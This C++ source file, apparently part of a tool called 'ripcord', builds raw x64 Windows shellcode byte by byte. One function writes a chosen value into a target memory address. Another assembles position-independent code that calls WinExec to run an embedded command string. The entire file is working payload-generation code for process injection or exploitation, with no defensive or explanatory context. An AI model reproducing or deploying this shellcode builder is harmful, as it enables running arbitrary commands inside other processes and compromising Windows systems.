#include "ripcord/payload/forge.hpp"

#include <windows.h>

namespace ripcord {
namespace {

void put_u32(std::vector<std::uint8_t>& out, std::uint32_t value) {
    out.push_back(static_cast<std::uint8_t>(value));
    out.push_back(static_cast<std::uint8_t>(value >> 8));
    out.push_back(static_cast<std::uint8_t>(value >> 16));
    out.push_back(static_cast<std::uint8_t>(value >> 24));
}

void put_u64(std::vector<std::uint8_t>& out, std::uint64_t value) {
    for (int i = 0; i < 8; ++i) {
        out.push_back(static_cast<std::uint8_t>(value >> (8 * i)));
    }
}

} // namespace

std::vector<std::uint8_t> forge_signal(void* target, std::uint32_t value) {
    std::vector<std::uint8_t> code;

    // mov rax, target
    code.push_back(0x48);
    code.push_back(0xB8);
    put_u64(code, reinterpret_cast<std::uint64_t>(target));

    // mov ecx, value
    code.push_back(0xB9);
    put_u32(code, value);

    // mov dword ptr [rax], ecx
    code.push_back(0x89);
    code.push_back(0x08);

    // ret
    code.push_back(0xC3);

    return code;
}

std::vector<std::uint8_t> forge_launch(const std::string& command, void* winexec) {
    std::vector<std::uint8_t> code;

    // sub rsp, 0x20   ; reserve shadow space, preserve 16-byte alignment
    code.insert(code.end(), {0x48, 0x83, 0xEC, 0x20});

    // mov rax, winexec
    code.push_back(0x48);
    code.push_back(0xB8);
    put_u64(code, reinterpret_cast<std::uint64_t>(winexec));

    // lea rcx, [rip + disp]   ; points at the command string appended below
    code.push_back(0x48);
    code.push_back(0x8D);
    code.push_back(0x0D);
    const std::size_t disp_offset = code.size();
    put_u32(code, 0);

    // mov edx, SW_SHOWNORMAL
    code.push_back(0xBA);
    put_u32(code, 1);

    // call rax
    code.push_back(0xFF);
    code.push_back(0xD0);

    // add rsp, 0x20
    code.insert(code.end(), {0x48, 0x83, 0xC4, 0x20});

    // ret
    code.push_back(0xC3);

    const std::size_t string_offset = code.size();
    for (char c : command) {
        code.push_back(static_cast<std::uint8_t>(c));
    }
    code.push_back(0x00);

    // The displacement is relative to the end of the lea instruction.
    const std::size_t lea_end = disp_offset + 4;
    const auto disp = static_cast<std::int32_t>(string_offset) -
                      static_cast<std::int32_t>(lea_end);
    code[disp_offset + 0] = static_cast<std::uint8_t>(disp);
    code[disp_offset + 1] = static_cast<std::uint8_t>(disp >> 8);
    code[disp_offset + 2] = static_cast<std::uint8_t>(disp >> 16);
    code[disp_offset + 3] = static_cast<std::uint8_t>(disp >> 24);

    return code;
}

} // namespace ripcord
